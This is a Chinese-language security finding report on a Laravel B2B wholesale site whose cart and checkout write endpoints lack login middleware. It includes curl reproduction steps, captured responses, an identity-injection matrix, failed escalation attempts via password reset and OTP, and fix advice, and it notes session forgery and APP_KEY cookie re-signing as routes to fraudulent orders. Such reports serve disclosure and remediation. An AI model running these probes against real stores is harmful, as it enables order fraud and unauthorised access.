# B2B 批发站 4 条购物车/结算写入口漏挂登录鉴权中间件（含 Laravel 内部异常回显）

## 一、定性（先读这段，避免误升级）

同一应用内**鉴权分层不一致**：

| 方法 | 路径 | 匿名响应 | 说明 |
|---|---|---|---|
| POST | `/carts` | 200 / 81B `{"status":"fail","message":"Attempt to read property \"id\" on null","data":null}` | 进入控制器，回显框架内部异常（CWE-209） |
| PUT | `/carts/{id}` | 200 / 148B `{"status":"success","message":"Updated Successfully!","data":{"carts":[],"quantity":0,"quantity_all":0,"amount":"0.0000","amount_format":"$0.0000"}}` | 任意/不存在 id 一律 success |
| DELETE | `/carts/{id}` | 200 / 148B `{"status":"success","message":"Deleted Successfully!", ...同上}` | 同上 |
| PUT | `/checkout` | 422 / 64B `{"status":"fail","message":"Empty selected products.","data":[]}` | 进入计价逻辑 |
| POST | `/checkout/confirm` | 200 / 66B `{"status":"fail","message":"Empty selected products.","data":null}` | 进入建单逻辑 |

同批**读接口与支付插件鉴权正常**：

- `GET /wholesale/cart`、`GET /wholesale/cart/price_total`、`GET /wholesale/order/list`、`GET /wholesale/home` → **401 / 32B** `{"message":"Please login first"}`
- `POST /x_wallet_pay/pay_order` → 200 / 67B `{"code":-1,"msg":"Please log in first before using wallet payment"}`
- `GET /checkout` → 301 回站点根，`GET /checkout/confirm` → 405 `Allow: POST`，`GET /wholesale/order/retry_email` → 405 `Allow: GET, HEAD`（路由真实存在）

即：**鉴权只挂在部分下游读接口与支付插件上，4 条写入口裸奔**。

**当前不可升级为鉴权绕过 / 访问控制验证写**：未取得任何非空身份，未落库购物车，未建成订单，未读到兑换凭证，响应恒 `status=fail`。价值在于：一旦某条链路能让 `guard()` 取到任意 user 上下文（会话伪造、Cookie 反序列化、`APP_KEY` 泄露后重签 Cookie 等），这 4 个端点就是现成的、无需额外绕鉴权的**写入 / 计价 / 建单**入口，直接支撑「低价或零元下单 → 发卡」链路。

定级 **low**（auth-validate control：鉴权控制缺失 + 内部异常回显）。

## 二、前置条件

- **零账号、零 Cookie**。
- 需先从登录页 `meta[name=csrf-token]` 取一个 CSRF token —— 该 token **匿名即可取得**，不构成身份。
- 会话里只会有服务端自己下发的空壳 Cookie：`XSRF-TOKEN`、`hc_b2b_pin_session`（前缀随产品变化），无任何身份 Cookie。
- curl 一律 `--noproxy '*'` 直连（走本机/平台代理会改写响应，是本类目标最常见的假阴性来源）。
- 请求头：`Content-Type: application/json`、`Accept: application/json`、`X-CSRF-TOKEN: <token>`、`X-Requested-With: XMLHttpRequest`、`Referer: https://<host>/wholesale/login`。

## 三、复现步骤（0→5 顺序不能颠倒）

### 0) 基线：登录页匿名可访问、能取 CSRF、会话是空壳

```bash
T=https://b2b.<主域>
curl -sk --noproxy '*' -c cj.txt "$T/wholesale/login" -o login.html \
  -w 'login=%{http_code}/%{size_download}\n'
CSRF=$(grep -o 'name="csrf-token" content="[^"]*"' login.html | sed 's/.*content="//;s/"$//')
```

期望：`200`，HTML 内约 89.5KB、含 40 位 `csrf-token`；`Set-Cookie` 只有 `XSRF-TOKEN` 与 `hc_b2b_pin_session`。

### 1) 主判据 A：`POST /carts` 零认证进入控制器 + 回显框架内部异常

```bash
curl -sk --noproxy '*' -b cj.txt -D- -X POST "$T/carts" \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  -H 'X-Requested-With: XMLHttpRequest' -H "X-CSRF-TOKEN: $CSRF" \
  -H "Referer: $T/wholesale/login" \
  --data-binary '{"sku_id":5226,"quantity":1,"buy_now":0}'
```

实测：

```
HTTP 200 / 81B
{"status":"fail","message":"Attempt to read property \"id\" on null","data":null}
```

要点：`200` 而非 `401/419`，且报错文案是 **PHP/Laravel 层的属性访问异常原文** ⇒ 请求已穿过路由与中间件栈、真正进入控制器方法体（`auth()->user()->id` 之类在 null 上取属性）。

### 2) 主判据 B：`PUT|DELETE /carts/{id}` 无归属/存在性校验（零副作用证明）

```bash
# 不存在的 id，纯零副作用
curl -sk --noproxy '*' -b cj.txt -X PUT "$T/carts/999999991" \
  -H 'Content-Type: application/json' -H 'X-Requested-With: XMLHttpRequest' \
  -H "X-CSRF-TOKEN: $CSRF" --data-binary '{"sku_id":5226,"quantity":1}'
curl -sk --noproxy '*' -b cj.txt -X DELETE "$T/carts/999999991" \
  -H 'X-Requested-With: XMLHttpRequest' -H "X-CSRF-TOKEN: $CSRF"
```

实测：

```
PUT    /carts/999999991 -> 200 / 148B {"status":"success","message":"Updated Successfully!","data":{"carts":[],"quantity":0,"quantity_all":0,"amount":"0.0000","amount_format":"$0.0000"}}
PUT    /carts/1         -> 200 / 148B 与上一行逐字节相同   （无 404、无归属校验、无 id 校验）
DELETE /carts/999999991 -> 200 / 148B {"status":"success","message":"Deleted Successfully!", ...同上}
```

判据：**存在的 id 与不存在的 id、他人的 id 与自己的 id 响应完全一致** ⇒ 服务端既不做存在性校验也不做归属校验。若存在 user 上下文，这就是免鉴权的任意购物车改写/删除原语。

### 3) 主判据 C：两个结算写入口同样零认证进入

```bash
curl -sk --noproxy '*' -b cj.txt -X PUT "$T/checkout" \
  -H 'Content-Type: application/json' -H 'X-Requested-With: XMLHttpRequest' \
  -H "X-CSRF-TOKEN: $CSRF" --data-binary '{"cart_ids":[1]}'
# -> 422 / 64B {"status":"fail","message":"Empty selected products.","data":[]}

curl -sk --noproxy '*' -b cj.txt -X POST "$T/checkout/confirm" \
  -H 'Content-Type: application/json' -H 'X-Requested-With: XMLHttpRequest' \
  -H "X-CSRF-TOKEN: $CSRF" --data-binary '{}'
# -> 200 / 66B {"status":"fail","message":"Empty selected products.","data":null}
```

注意与 `/carts` 的差别：这里**先撞到「空商品」业务校验**，不是 user 空指针。同样证明请求进入控制器（未登录若被 auth 中间件拦截，根本走不到商品校验）。带非空体（如 `{"customer_id":134}`）也是逐字节同样的 66B ⇒ 该校验顺序在身份解析之前。

### 4) 对照（必做）：同一会话同一出口，读接口必须 401

```bash
for p in /wholesale/cart /wholesale/cart/price_total \
         '/wholesale/order/list?page=1&pageSize=1' /wholesale/home; do
  curl -sk --noproxy '*' -b cj.txt -o /dev/null \
    -w "$p -> %{http_code} %{size_download}\n" \
    -H 'Accept: application/json' -H 'X-Requested-With: XMLHttpRequest' "$T$p"
done
```

实测：

```
/wholesale/cart                 -> 401 / 32B {"message":"Please login first"}
/wholesale/cart/price_total     -> 401 / 32B
/wholesale/order/list?page=1&pageSize=1 -> 401 / 32B
/wholesale/home                 -> 401 / 32B
POST /x_wallet_pay/pay_order {"order_no":"9999999999"}
                                -> 200 / 67B {"code":-1,"msg":"Please log in first before using wallet payment"}
```

**没有这一步，结论无效**：只有读到 401，才能排除「整站鉴权失效 / 全站都不校验」的解释，坐实「鉴权只挂在个别下游读接口与支付插件，写入口裸奔」。

## 四、身份注入矩阵（证明「不是参数问题，而是鉴权缺失」）

向 `POST /carts` 依次注入（每组先重建会话、重取 CSRF，避免 419 污染结果）：

| 注入面 | 取值 |
|---|---|
| body 字段 | `customer_id` / `user_id` / `customerId` / `userId` / `id` / `auth_id`，各试 `134`、`1`、`2`、`"134"` |
| body 嵌套 | `user{id:134}` / `customer{id:134}` / `auth{id:134}` / `user_id{id:134}` |
| query 参数 | `?customer_id=134` / `?user_id=134` |
| header | `X-Customer-Id` / `X-User-Id` / `X-Customer` / `Customer-Id` / `X-Auth-User` / `X-Forwarded-User` / `X-Remote-User` |
| Cookie | `customer_id` / `user_id` / `auth_id` / `hc_b2b_customer_id` / `b2b_customer_id` |
| Authorization | 5 个 `Bearer` 变体 |
| 编码 | `application/x-www-form-urlencoded` 表单式提交 |

结果：穿透 CSRF 的 39 次全部 `HTTP 200 / 81B`，响应体与基线**逐字节相同**（无长度差、无状态码分叉）。`/checkout/confirm` 追加身份字段同样恒 `200 / 66B`。

结论：控制器**不读取任何客户端传入的身份字段**，身份注入不可成立；缺陷是纯粹的路由中间件缺失。

## 五、升级尝试与负面证据（为什么没打成访问控制验证）

尝试拿一个真实 user 上下文，两处硬卡点均已定位（实测走死，供复用者省时间）：

### 5.1 改密可成功，但不建立会话

```
POST /forgotten/send_code {"email":"<REDACTED_EMAIL>"}        -> 200 / 92B success
（信箱取码：<REDACTED_OTP>，邮件正文 "Verification Code: <REDACTED_OTP>"）
POST /forgotten/password {"email":"<REDACTED_EMAIL>","code":"<REDACTED_OTP>",
      "password":"<REDACTED>","password_confirmation":"<REDACTED>"}
   -> 200 / 59B {"status":"success","message":"Password updated","data":[]}   ⇒ 口令确实被改写
同会话立刻 GET /wholesale/home、/wholesale/cart、/wholesale/order/list、/wholesale/cart/price_total
   -> 全 401 {"message":"Please login first"}                                  ⇒ 改密不建立会话
```

另外验证码与邮箱强绑定：A 的码打 B 邮箱/不存在邮箱 → `422 {"status":"fail","message":"Verify code error!"}`，打 A → 200 `Password updated`。故**改密不能作用于他人账号**，也不产生会话。

### 5.2 登录两步走死 —— OTP 通道整体不可用

```
POST /wholesale/login {"email":...,"password":"<正确口令>"}（无 code）-> 422 / 58B {"status":"fail","message":"Verify code error!"}
POST /wholesale/login {"...","code":""}                            -> 422 / 58B 同上
POST /wholesale/login/code  三档口令（旧 / 新 / 错）                -> 恒 200 / 30B {"code":1,"msg":"Send failed"}
随后 95–110s 轮询信箱：只有 "Customer Forgotten" 模板来信，无任何登录验证码
```

⇒ 登录必须带 code，而 code 通道整体不可用（三档同形，非口令问题、非封禁）。

## 六、判据汇总（三条同时成立才落库）

1. 零 Cookie（会话仅 `XSRF-TOKEN` + `*_pin_session`）带匿名 CSRF 打 4 个写入口 → **200/422**，响应体是本应用的 JSON 业务/异常结构（不是网关 401/403/419）；
2. `POST /carts` 响应中回显**框架内部异常语句**（`Attempt to read property "id" on null`）；`PUT|DELETE /carts/{任意 id}` 对存在/不存在/非本人 id 响应逐字节相同；
3. 同批同出口读接口 `/wholesale/*` → **401 `Please login first`**（证伪「全站无鉴权」）。

## 七、证伪条件（任一条成立即本结论不成立）

- (a) 零 Cookie 的 `POST /carts` 返回 401/419 而**不是 200**；
- (b) 注入任一身份字段后响应长度/文案/状态码发生变化（说明控制器确实消费了客户端身份，性质将变成更严重的鉴权缺陷，须重新定级）；
- (c) 匿名 `PUT|DELETE /carts/{id}` 后任何途径（任何需登录接口、他人会话、后台）能读到该 cart 行 —— 说明缺口可升级为访问控制验证写；
- (d) `POST /wholesale/login/code` 返回 `code:0` 且信箱收到登录验证码 —— 说明存在可拿到 user 上下文的路径。

本目标实测 (a)(b)(c)(d) 均未出现。原 finding 另有 39 档身份注入全部 200/81B 逐字同形。

## 八、影响边界（如实，别夸大）

- 只主张「4 条写入口缺鉴权中间件 + 内部异常语句回显 + cart_id 无归属校验」这一可复现缺陷。
- **未**取得任何非空身份，**未**落库购物车（响应 `carts` 恒 `[]`），**未**建成订单，**未**读到兑换凭证。
- 因控制器无 user 时直接抛异常或空转，该缺口当前**不可升级为鉴权绕过 / 访问控制验证写**。
- 真正的杠杆：若在别处拿到任意 user 上下文（会话伪造 / Cookie 反序列化 / `APP_KEY` 泄露后重签 / 其他链路），`POST /carts` → `PUT /checkout` → `POST /checkout/confirm` 即为一条无需额外绕鉴权的**下单/建单通道**；`PUT|DELETE /carts/{id}` 则是对任意购物车行的改写/删除原语（无归属校验）。
- 响应体量差异可作内部行为探针：`/carts` 81B（user 空指针分支）vs `/checkout` 64B / `/checkout/confirm` 66B（空商品分支），可判断服务端购物车快照与 user 判空点的先后关系。

## 九、失败时的常见原因

| 现象 | 原因 |
|---|---|
| `419 {"message":"CSRF token mismatch."}` | 换过 Cookie（重建会话或注入 Cookie 测试）却没刷新 `X-CSRF-TOKEN`；每次重建会话都要重取 token |
| `401 {"message":"Please login first"}` | 打到了 `/wholesale/*` 读接口，或路径带了 `/wholesale` 前缀；写入口是 `/carts`、`/carts/{id}`、`/checkout`、`/checkout/confirm` |
| 403 / 502 / 空响应 | 走了本机/平台代理或被 CDN 拦截；`--noproxy '*'` 直连，必要时 `--resolve <host>:443:<源站IP>` |
| 200 但返回 HTML 登录页 | 命中的是前端路由而非同名 API；补 `Content-Type: application/json` + `Accept: application/json` + `X-Requested-With: XMLHttpRequest` |
| `{"status":"fail","message":"Empty selected products."}` | 正常现象：`/checkout`、`/checkout/confirm` 的空商品校验先于身份解析；判据看状态码 200/422 + 进入业务层，不要期待 user 异常 |
| `PUT|DELETE /carts/{id}` 返回 404 | 说明该目标版本已补归属/存在性校验，本条不适用（记录为已修复） |

## 十、与同站其它条目的区分（别混判）

- `/api/v1/*` 数组型参数 → 500 未捕获异常（无回显、无绕过）：**不同端点、不同缺陷**；
- `POST /api/v1/token` 限速分桶键 = app_id：**限速缺陷**，与本案无关；
- `GET /wholesale/data` 由 query 参数决定客户等级：**读侧访问控制**，与本案写入口缺鉴权互补；
- 本案：**4 条写入口零认证 + 框架内部异常回显 + cart_id 无归属校验**。

## 十一、修复建议

给 `POST /carts`、`PUT|DELETE /carts/{id}`、`PUT /checkout`、`POST /checkout/confirm` 显式挂 `auth` 中间件（与 `/wholesale/*` 保持一致），并在 `PUT|DELETE /carts/{id}` 内加 cart 归属校验；全局 `Handler::render` 对未捕获异常统一返回脱敏文案，禁止把框架内部异常 `message` 直接回显给客户端。